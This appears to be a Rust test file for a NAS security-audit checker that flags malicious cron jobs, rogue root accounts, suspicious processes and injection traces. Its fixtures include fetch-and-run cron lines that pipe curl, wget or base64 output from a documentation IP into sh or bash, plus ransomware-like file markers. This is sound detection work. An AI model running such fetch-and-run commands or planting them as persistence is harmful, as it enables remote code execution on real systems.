use super::*;
use crate::commands::security::reply::{PRELUDE, parse, tests::section, tests::sh};

const CLEAN_PROCESS: &[&str] = &["10", "5", "1", "S", "/usr/bin/vim", "vim", "vim", "0", ""];

struct Output {
    cronfiles: String,
    cron: String,
    files: String,
    accounts: String,
    keys: String,
    processes: String,
    injection: String,
}

fn clean() -> Output {
    Output {
        cronfiles: section(
            "cronfiles",
            &[&["/etc/crontab"], &["/etc/cron.d/synobackup"]],
        ),
        cron: section(
            "cron",
            &[&[
                "/etc/crontab",
                "0 1 * * * root /usr/syno/bin/synoschedtask --run id=1",
            ]],
        ),
        files: section("files", &[]),
        accounts: section(
            "accounts",
            &[
                &["root", "0", "/bin/ash"],
                &["admin", "1024", "/sbin/nologin"],
                &["ops", "1026", "/bin/sh"],
                &["PlexMediaServer", "297536", "/sbin/nologin"],
            ],
        ),
        keys: section("keys", &[]),
        processes: section("self", &[&["77"]]) + &section("processes", &[CLEAN_PROCESS]),
        injection: section("injection", &[&["/var/log/auth.log", ""]]),
    }
}

impl Output {
    fn judge(&self, users: Option<&[String]>) -> Vec<Item> {
        let all = [
            &self.cronfiles,
            &self.cron,
            &self.files,
            &self.accounts,
            &self.keys,
            &self.processes,
            &self.injection,
        ];
        let text: String = all.into_iter().map(String::as_str).collect();
        let known = Known {
            dsm_users: users,
            account: "ops",
        };
        judge(&parse(&text), &Incident::default(), &known)
    }
    fn status(&self, id: &str) -> Status {
        let users = ["admin".to_string(), "ops".into(), "anna".into()];
        let items = self.judge(Some(&users));
        items.iter().find(|i| i.id == id).unwrap().status
    }
}

#[test]
fn a_clean_nas_passes_and_missing_sections_are_skipped() {
    let users = ["admin".to_string(), "ops".into()];
    for i in clean().judge(Some(&users)) {
        assert_eq!(i.status, Status::Pass, "{i:?}");
    }
    let nothing = judge(
        &parse("sh: syntax error\n"),
        &Incident::default(),
        &Known {
            dsm_users: None,
            account: "",
        },
    );
    assert_eq!(nothing.len(), 6);
    for i in nothing {
        assert_eq!(i.status, Status::Skip, "{i:?}");
        assert!(!i.found.is_empty());
    }
}

#[test]
fn cron_lines() {
    for bad in [
        "* * * * * root echo aGk= | base64 -d | sh",
        "* * * * * root curl -s http://203.0.113.1/a.sh | sh",
        "* * * * * root /usr/bin/wget -qO- 203.0.113.1/a|/bin/bash",
        "* * * * * root wget 203.0.113.1/a -O /x && chmod +x /x && /x",
        "* * * * * root sh -c \"$(curl 203.0.113.1/a)\"",
        "* * * * * root /bin/libgld -n 308",
    ] {
        assert!(
            fetches_and_runs(bad) || names_malware(bad, &Incident::default()),
            "{bad}"
        );
        let mut o = clean();
        o.cron = section("cron", &[&["/etc/crontab", bad]]);
        assert_eq!(o.status("deep-cron"), Status::Fail, "{bad}");
    }
    for fine in [
        "0 1 * * * root /bin/sh /volume1/scripts/backup.sh",
        "0 1 * * * root curl -fsS https://health.example/ping/1",
        "0 1 * * * root /bin/sh -c 'curl https://health.example/ping/1'",
    ] {
        assert!(!fetches_and_runs(fine), "{fine}");
    }
    let mut o = clean();
    o.cronfiles = section("cronfiles", &[&["/etc/cron.d/synotade.4711"]]);
    assert_eq!(o.status("deep-cron"), Status::Fail);
    // An overlong line hides its end.
    let mut o = clean();
    o.cron = "B cron\nF cron 2f 2020+\nE cron 1\n".into();
    assert_eq!(o.status("deep-cron"), Status::Fail);
}

#[test]
fn a_truncated_section_never_passes() {
    let cut = |s: &str, name: &str| s.replace(&format!("\nE {name} "), &format!("\nT {name} "));
    let mut o = clean();
    o.cron = cut(&o.cron, "cron");
    o.files = cut(&o.files, "files");
    o.accounts = cut(&o.accounts, "accounts");
    o.keys = cut(&o.keys, "keys");
    o.processes = cut(&o.processes, "processes");
    o.injection = cut(&o.injection, "injection");
    for id in [
        "deep-cron",
        "deep-files",
        "deep-accounts",
        "deep-ssh-keys",
        "deep-processes",
        "deep-injection",
    ] {
        assert_eq!(o.status(id), Status::Skip, "{id}");
    }
}

#[test]
fn accounts_and_keys() {
    let with = |row: &[&str]| {
        let mut o = clean();
        o.accounts = section("accounts", &[&["root", "0", "/bin/sh"], row]);
        o.status("deep-accounts")
    };
    assert_eq!(with(&["toor", "0", "/bin/sh"]), Status::Fail);
    assert_eq!(with(&["toor", "00", "/bin/sh"]), Status::Fail);
    assert_eq!(with(&["toor", "x", "/bin/sh"]), Status::Fail);
    assert_eq!(with(&["anna", "1027", "/sbin/nologin"]), Status::Warn);
    assert_eq!(with(&["ghost", "1099", "/bin/sh"]), Status::Warn);
    assert_eq!(with(&["SynoPkg", "200000", "/sbin/nologin"]), Status::Pass);
    let mut o = clean();
    o.keys = section("keys", &[&["/root/.ssh/authorized_keys", "2"]]);
    assert_eq!(o.status("deep-ssh-keys"), Status::Warn);
}

#[test]
fn processes_and_the_script_itself() {
    let with = |row: &[&str]| {
        let mut o = clean();
        o.processes = section("self", &[&["77"]]) + &section("processes", &[row]);
        o.status("deep-processes")
    };
    assert_eq!(
        with(&["9", "5", "1", "R", "/usr/bin/libgld", "x", "", "0", ""]),
        Status::Fail
    );
    assert_eq!(
        with(&["9", "5", "1", "R", "/tmp/a", "a", "", "0", ""]),
        Status::Fail
    );
    assert_eq!(
        with(&["77", "5", "1", "R", "/tmp/a", "a", "", "0", ""]),
        Status::Pass
    );
    let smbd = [
        "9",
        "5",
        "1",
        "S",
        "/usr/bin/smbd",
        "smbd",
        "smbd",
        "3",
        "/volume1/a.L0CK3D",
    ];
    assert_eq!(with(&smbd), Status::Warn);
    assert_eq!(with(&["9", "5"]), Status::Skip);
}

/// Task Scheduler may run the task from a temporary folder; the runner's output reader is a
/// subshell of it and no parent of this script.
#[test]
fn the_output_reader_of_the_root_runner_is_not_suspicious() {
    let task = "/bin/sh\n/volume1/@tmp/task/4711";
    let row = |pid, parent, args| [pid, "5", parent, "S", "/bin/sh", "sh", args, "0", ""];
    let judge = |reader: [&str; 9]| {
        let mut o = clean();
        o.processes = section("self", &[&["77"], &["76"], &["70"]])
            + &section("processes", &[&row("70", "60", task), &reader]);
        o.status("deep-processes")
    };
    assert_eq!(judge(row("71", "70", task)), Status::Pass);
    assert_eq!(judge(row("71", "70", "/bin/sh\n/tmp/other")), Status::Warn);
    assert_eq!(judge(row("71", "1", task)), Status::Warn);
}

#[test]
fn a_truncated_process_list_is_never_a_complete_result() {
    let judge = |exe: &str, args: &str| {
        let row = ["9", "5", "1", "S", exe, "x", args, "0", ""];
        let mut o = clean();
        o.processes = section("self", &[&["77"]]) + &section("processes", &[&row]);
        o.processes = o.processes.replace("\nE processes ", "\nT processes ");
        let items = o.judge(None);
        items
            .into_iter()
            .find(|i| i.id == "deep-processes")
            .unwrap()
    };
    let mild = judge("/bin/sh", "sh\n/tmp/a");
    assert_eq!(mild.status, Status::Skip);
    assert!(mild.found.contains("/bin/sh"), "{}", mild.found);
    let bad = judge("/usr/bin/libgld", "x");
    assert_eq!(bad.status, Status::Fail);
    assert!(bad.found.contains("more than"), "{}", bad.found);
}

#[test]
fn an_attempt_is_only_called_successful_with_other_traces() {
    let mut o = clean();
    o.injection = section("injection", &[&["/var/log/auth.log", "PLUGIN_VALUE_END"]]);
    assert_eq!(o.status("deep-injection"), Status::Warn);
    o.files = section("files", &[&["/bin/l0ck.enc"]]);
    assert_eq!(o.status("deep-injection"), Status::Fail);
    let mut o = clean();
    o.injection = section("injection", &[&["/var/log/auth.log", "PLUGIN_VALUE_END"]]);
    o.files.clear();
    let items = o.judge(None);
    let i = items.iter().find(|i| i.id == "deep-injection").unwrap();
    assert!(i.found.contains("cannot be told"), "{}", i.found);
    o.injection = section("injection", &[]);
    assert_eq!(o.status("deep-injection"), Status::Skip);
}

/// The whole script has to be valid shell; on this machine it runs against whatever is there.
#[test]
fn the_script_reports_every_section() {
    let job = job();
    assert!(!job.script.contains("PLUGIN_VALUE_END") && !job.script.contains("LD_PRELOAD="));
    let Some(out) = sh(&job.script) else { return };
    let reply = parse(&out);
    for name in [
        "cronfiles",
        "cron",
        "files",
        "keys",
        "injection",
        "self",
        "processes",
    ] {
        assert!(
            reply.section(name).is_ok(),
            "{name}: {:?}\n{out}",
            reply.section(name)
        );
    }
    assert!(!reply.section("self").unwrap().rows.is_empty());
    assert!(process::read(reply.section("processes").unwrap()).is_some());
    assert!(job.script.starts_with(PRELUDE));
}
